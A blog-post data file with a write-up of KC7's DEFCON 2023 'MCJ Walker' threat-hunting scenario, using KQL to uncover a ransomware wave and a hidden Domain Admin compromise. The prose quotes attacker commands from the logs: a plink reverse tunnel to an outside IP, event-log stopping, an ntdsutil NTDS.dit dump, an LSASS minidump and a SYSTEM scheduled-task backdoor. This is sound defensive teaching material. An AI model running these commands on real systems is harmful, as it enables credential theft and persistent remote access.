window.PL1_POSTS.push({
  slug: "defcon2023-writeup-impossible-identity-crisis",
  title: "MCJ Walker (DEFCON2023) write-up: an impossible identity crisis",
  subtitle: "Unwinding two overlapping intrusions at CJ Walker: a loud BitLocker ransomware wave on 164 hosts hiding a quiet Domain Admin compromise underneath.",
  date: "2026-12-16",
  readTime: "15 min read",
  category: ["KC7", "WRITE-UP"],
  mitre: ["T1566.002", "T1110.003", "T1003.001", "T1003.003", "T1053.005", "T1486"],
  summary: "Walkthrough of KC7's DEFCON 2023 track: expanding phishing infra via PassiveDNS, filtering out noisy WMI logs, and catching silent LSASS and NTDS.dit theft behind a ransomware wave.",
  sections: [
    {
      id: "two-adversaries-trap",
      heading: "01. Two adversaries at once",
      blocks: [
        {
          type: "p",
          text: "KC7's custom scenario for DEFCON 2023 features `MCJ Walker (mcjwalker.com)`, a manufacturing company with 1800+ employees. This track was only solved by <0.1% of the analysts on the platform. The difficulty rating is `Don't Bother` and I understood why: **two unrelated intrusions happening in the same week**. One crew detonates BitLocker ransomware across more than a hundred machines, while the other quietly sprays passwords, steals Domain Admin credentials, and exfiltrates R&D files."
        },
        {
          type: "p",
          text: "When ransomware lights up 164 hosts, it eats all your attention. I unwound the ransomware chain first so I could get it out of the way, then stepped back to hunt for whatever did not belong to them."
        }
      ]
    },
    {
      id: "unwinding-bitlocker",
      heading: "02. Unwinding BitLocker back to patient zero",
      blocks: [
        {
          type: "p",
          text: "With 164 hosts showing a BitLocker recovery screen reading `Your drives are Encrypted! Contact us immediately: killmonger@onionmail.org`, I started by querying `ProcessEvents` for `RecoveryKeyMessage` (or `HKLM\\SOFTWARE\\Policies\\Microsoft\\FVE`). That scopes the wave to 164 hosts between `2323-07-31T12:26:52Z` and `2323-07-31T15:56:33Z` and puts patient zero right at the top."
        },
        {
          type: "p",
          text: "The earliest machine hit was **`XOGC-DESKTOP`**, owned by Warehouse Supervisor **Dan Haley** (`dahaley`, `10.10.2.24`). Pulling all `ProcessEvents` and `FileCreationEvents` on `XOGC-DESKTOP` over the prior week gave me the full pre-ransomware timeline:"
        },
        {
          type: "code",
          language: "kql",
          title: "01_patient_zero_timeline.kql",
          code: `// Scope the ransomware wave and find the earliest host
ProcessEvents
| where process_commandline has "RecoveryKeyMessage"
| summarize hosts = dcount(hostname), first = min(timestamp), last = max(timestamp)

// Check XOGC-DESKTOP activity leading up to detonation
ProcessEvents
| where hostname == "XOGC-DESKTOP"
| project timestamp, parent_process_name, process_name, process_commandline
| order by timestamp asc`
        },
        {
          type: "p",
          text: "Reading `XOGC-DESKTOP` chronologically is pretty straightforward. On `2323-07-31` right around detonation, they killed logging (`net stop eventlog /y`) and enabled BitLocker (`ADD-WindowsFeature BitLocker -Restart`). Five days earlier (`2323-07-26`), they set up persistence and tunneling: creating `C:\\ProgramData\\Microsoft\\Windows\\DllHost\\`, dropping a masqueraded `dllhost.exe` (`e3eac25c...7cd2`, flagged as **`Riskware/Frp`**, Fast Reverse Proxy), and running `plink.exe` (`-R 0.0.0.0:1251:127.0.0.1:3389 102.17.151.174 -P 22 -l forward -pw Socks@123`) to forward RDP out over SSH."
        },
        {
          type: "p",
          text: "Checking `FileCreationEvents` on `XOGC-DESKTOP` just seconds before `dllhost.exe` ran (`2323-07-26 12:10:15Z`) catches Dan Haley's browser downloading **`Renewable_Energy_Investment.docx`** (`31beba23...8ec7`). Looking up `10.10.2.24` in `OutboundNetworkEvents` gives the download URL (`https://renewableenergy.com/public/share/published/Renewable_Energy_Investment.docx`), which pivots straight into `Email`."
        }
      ]
    },
    {
      id: "scoping-phishing-infra",
      heading: "03. Scoping the phishing campaign",
      blocks: [
        {
          type: "p",
          text: "That download came from a phishing email on `2323-07-26T11:47:24Z` sent by `org_competition@yandex.com` with subject `[EXTERNAL] FW: Critical: Energy Supply Chain Disruption Alert.` to 17 employees. Stopping at that single sender misses almost the entire campaign."
        },
        {
          type: "p",
          text: "Pivoting across header fields and infrastructure expands the picture fast. Checking `reply_to` (`org@yandex.com`) jumps the target list from 17 to 115 employees. Extracting every link domain (`parse_url(link).Host`) from those `org@yandex.com` emails and searching `Email` for any sender using those 9 domains bumps it to 134 employees across 9 subjects. Taking the rarest domain (`energy-power.net`) into `PassiveDns` (`205.189.134.79` and `220.179.84.178`) uncovers 12 co-hosted sibling domains:"
        },
        {
          type: "code",
          language: "kql",
          title: "02_iterative_phishing_expansion.kql",
          code: `// Pivot from reply_to -> link domains -> all emails using those domains
let doms = Email
| where sender == "org@yandex.com" or reply_to == "org@yandex.com"
| extend host = tostring(parse_url(link).Host)
| where isnotempty(host)
| distinct host;
Email
| extend host = tostring(parse_url(link).Host)
| where host in (doms)
| summarize recipients = dcount(recipient), subjects = dcount(subject)

// Pivot via PassiveDns on the rarest domain for sibling infra
let ips = PassiveDns | where domain == "energy-power.net" | distinct ip;
PassiveDns
| where ip in (ips)
| summarize sibling_domains = dcount(domain), domains = make_set(domain)`
        },
        {
          type: "p",
          text: "Pulling all senders, `reply_to` addresses, co-hosted domains, and `.docx` attachment names together gives the full BitLocker campaign: 336 phishing emails across 5 sender/reply-to accounts, 305 delivered past the gateway (241 `CLEAN` + 64 `SUSPICIOUS`), and 305 downloads across 301 hosts."
        }
      ]
    },
    {
      id: "hunting-ghost-in-the-wire",
      heading: "04. Hunting the quiet intrusion underneath",
      blocks: [
        {
          type: "p",
          text: "Once the ransomware side was mapped, I went hunting for anything unrelated to `DllHost`, `plink`, or BitLocker. Encoded PowerShell (`-enc`) in `ProcessEvents` is usually one of the quickest ways to catch a second operator."
        },
        {
          type: "p",
          text: "Running `ProcessEvents | where process_commandline has \"-enc\"` immediately buries you in benign admin WMI telemetry (`Invoke-WmiMethod -ComputerName ...`, Base64 starting with `SW52b2tlLVdtaU1ldGhvZC`). Filtering out that repeating WMI prefix cleans up the results and immediately surfaces two strange commands across 4 R&D Directors' workstations (`IYIP-DESKTOP`, `JP0X-DESKTOP`, `JIRM-MACHINE`, `9A2B-MACHINE`)."
        },
        {
          type: "code",
          language: "kql",
          title: "03_hunt_encoded_powershell_and_schtasks.kql",
          code: `// Strip out benign WMI noise to spot unusual encoded PowerShell
ProcessEvents
| where process_commandline has "-enc"
| where not(process_commandline has "SW52b2tlLVdtaU1ldGhvZCAtQ29tcHV0ZXJOYW1l")
| summarize hits = count(), hosts = make_set(hostname) by process_commandline

// Check scheduled tasks across the fleet
ProcessEvents
| where process_name =~ "schtasks.exe"
| summarize hits = count(), hosts = dcount(hostname) by process_commandline`
        },
        {
          type: "p",
          text: "Decoding those blobs exposes the espionage track on `2323-07-30`: `Get-ChildItem ... Copy-Item` swept every `.docx`, `.ppt`, `.pdf`, and `.xlsx` into `C:\\ScooterEnergyResearch`, `Compress-Archive` packed them into **`ScooterEnergyResearch.zip`**, and a `[ChaR[]]`-obfuscated `Send-MailMessage` script emailed the archive out with subject **`Game Set Match`**. At the same time, the scheduled-task query caught an hourly SYSTEM backdoor (`schtasks /create /sc hourly /tn \"IsThisYourKing\" /tr \"C:\\\\Windows\\\\Temp\\\\ggwp.exe\" /ru SYSTEM`)."
        }
      ]
    },
    {
      id: "dc-dump-lsass-and-spray",
      heading: "05. Tracing the DC dump, LSASS theft, and password spray",
      blocks: [
        {
          type: "p",
          text: "Seeing `ScooterEnergyResearch.zip` across four R&D Directors' boxes pointed straight toward a Domain Controller compromise. Sure enough, `ProcessEvents` on `DOMAIN_CONTROLLER_01` shows **`teberry_domain_admin`** running `ntdsutil \"ac i ntds \"ifm\" \"create full C:\\Windows\\Temp\\Ntds_dit\" q q` at **`2323-07-30T15:29:43Z`**."
        },
        {
          type: "p",
          text: "I expected to find an LSASS dump on whichever box `teberry_domain_admin` logged in from. `AuthenticationEvents` on `DOMAIN_CONTROLLER_01` shows `teberry_domain_admin` coming in over RDP from `10.10.3.98` (`9Z3U-DESKTOP`, owned by **`biharrell`**), yet there was no LSASS dump on `9Z3U-DESKTOP`. Joining `Minidump` process events against historical `domain_admin` logins solved the gap: Teresa Berry had RDP'd onto **`XCMX-MACHINE`** (`jodrahota`, a sales workstation) back on `2323-06-11`, and the actor dumped LSASS (`comsvc.dll, Minidump 552 C:\\Windows\\Temp\\host.dmp full`) there on `2323-07-26`."
        },
        {
          type: "code",
          language: "kql",
          title: "04_trace_da_theft_and_initial_spray.kql",
          code: `// Where teberry_domain_admin logged into the DC from
AuthenticationEvents
| where hostname == "DOMAIN_CONTROLLER_01" and username == "teberry_domain_admin"
| join kind=inner (Employees | project ip_addr, username, name, hostname) on $left.src_ip == $right.ip_addr

// Where teberry_domain_admin credentials were actually dumped
let dumps = ProcessEvents | where process_commandline has "Minidump" | project dump_ts = timestamp, hostname, victim_user = username;
AuthenticationEvents
| where username has "domain_admin"
| join kind=inner dumps on hostname
| project login_ts = timestamp, dump_ts, hostname, victim_user, username

// Trace biharrell's initial compromise back to the spray User-Agent
AuthenticationEvents
| where user_agent == "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:69.0) Gecko/20100101 Firefox/69.0"
| summarize targeted = dcount(username), compromised = dcountif(username, result == "Successful Login")`
        },
        {
          type: "p",
          text: "Tracing how `biharrell` got hit first goes back to **`2323-06-22T11:33:58Z`** on `MAIL-SERVER01` (`src_ip = 176.191.116.208`). Pivoting on that login's `user_agent` (`Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:69.0) Gecko/20100101 Firefox/69.0`) uncovers a month-long **`Password Spray`** against `MAIL-SERVER01` targeting 718 accounts and landing 46."
        },
        {
          type: "table",
          headers: ["Track", "Initial Access", "Pivot / Tooling", "Impact"],
          rows: [
            ["BitLocker Crew", "336 phishing emails (`org@yandex.com` + 12 co-hosted domains, 305 downloads)", "`Renewable_Energy_Investment.docx` -> `dllhost.exe` (`Riskware/Frp`) + `plink.exe` (`102.17.151.174`)", "`net stop eventlog /y` + `RecoveryKeyMessage` (`killmonger@onionmail.org`) across 164 hosts"],
            ["Stealth Espionage", "Distributed `Password Spray` on `MAIL-SERVER01` (718 targeted, 46 compromised)", "`jodrahota` LSASS dump -> `teberry_domain_admin` -> `biharrell` pivot to `DOMAIN_CONTROLLER_01` (`ntdsutil`)", "`IsThisYourKing` (`ggwp.exe`) persistence + `ScooterEnergyResearch.zip` exfil (`Game Set Match`) from 4 R&D Directors"]
          ]
        },
        {
          type: "p",
          text: "Crazy scenario overall. One Domain Admin RDP session onto a sales machine (`XCMX-MACHINE`) six weeks earlier, mixed with no MFA on `MAIL-SERVER01`, gave the second crew keys to the whole domain right underneath a 164-host ransomware detonation."
        },
        {
          type: "p",
          text: "Difficulty rating `Don't Bother` and track only solved by <0.1% but hey, your boy got it :-)"
        },
        {
          type: "image",
          src: "images/MCJ_badge.png",
          alt: "KC7 MCJ Walker badge"
        }
      ]
    }
  ]
});
